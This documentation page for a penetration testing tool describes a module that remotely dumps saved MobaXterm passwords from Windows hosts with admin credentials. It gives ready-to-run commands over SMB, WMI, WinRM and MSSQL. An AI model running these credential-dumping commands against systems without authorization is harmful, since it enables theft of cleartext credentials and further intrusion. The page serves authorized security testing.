# `mobaxterm`

> Remotely dump MobaXterm credentials via RemoteRegistry or NTUSER.dat export

<p class="nxc-badges"><span class="nxc-badge nb-admin">Admin</span> <span class="nxc-badge nb-ph-credential-access">Cred access</span> <span class="nxc-badge nb-cat">Credential Dumping</span> <span class="nxc-badge nb-proto">smb</span> <span class="nxc-badge nb-proto">wmi</span> <span class="nxc-badge nb-proto">winrm</span> <span class="nxc-badge nb-proto">mssql</span></p>

| | |
|---|---|
| **Access tier** | You have admin-level access |
| **Phase** | :material-key-variant: Credential access / looting |
| **Protocols** | `smb`, `wmi`, `winrm`, `mssql` |
| **Requires** | `admin-cred` |
| **Produces** | <span class="nxc-badge nb-prod-hot">cleartext creds</span> |

!!! tip "When to use it"

    Extracts saved MobaXterm session passwords.

!!! note "Opsec / footprint"

    Reads registry/NTUSER.dat remotely.

??? note "Module options (`-o KEY=value`)"

    ```text
    No options available
    ```

## Usage

=== "smb"

    ```bash
    nxc smb <target> -u <user> -p <pass> -M mobaxterm
    ```

=== "wmi"

    ```bash
    nxc wmi <target> -u <user> -p <pass> -M mobaxterm
    ```

=== "winrm"

    ```bash
    nxc winrm <target> -u <user> -p <pass> -M mobaxterm
    ```

=== "mssql"

    ```bash
    nxc mssql <target> -u <user> -p <pass> -M mobaxterm
    ```

## See also

[`smb` protocol](../protocols/smb.md) · [`wmi` protocol](../protocols/wmi.md) · [`winrm` protocol](../protocols/winrm.md) · [`mssql` protocol](../protocols/mssql.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/mobaxterm.py` (34 lines)</small>
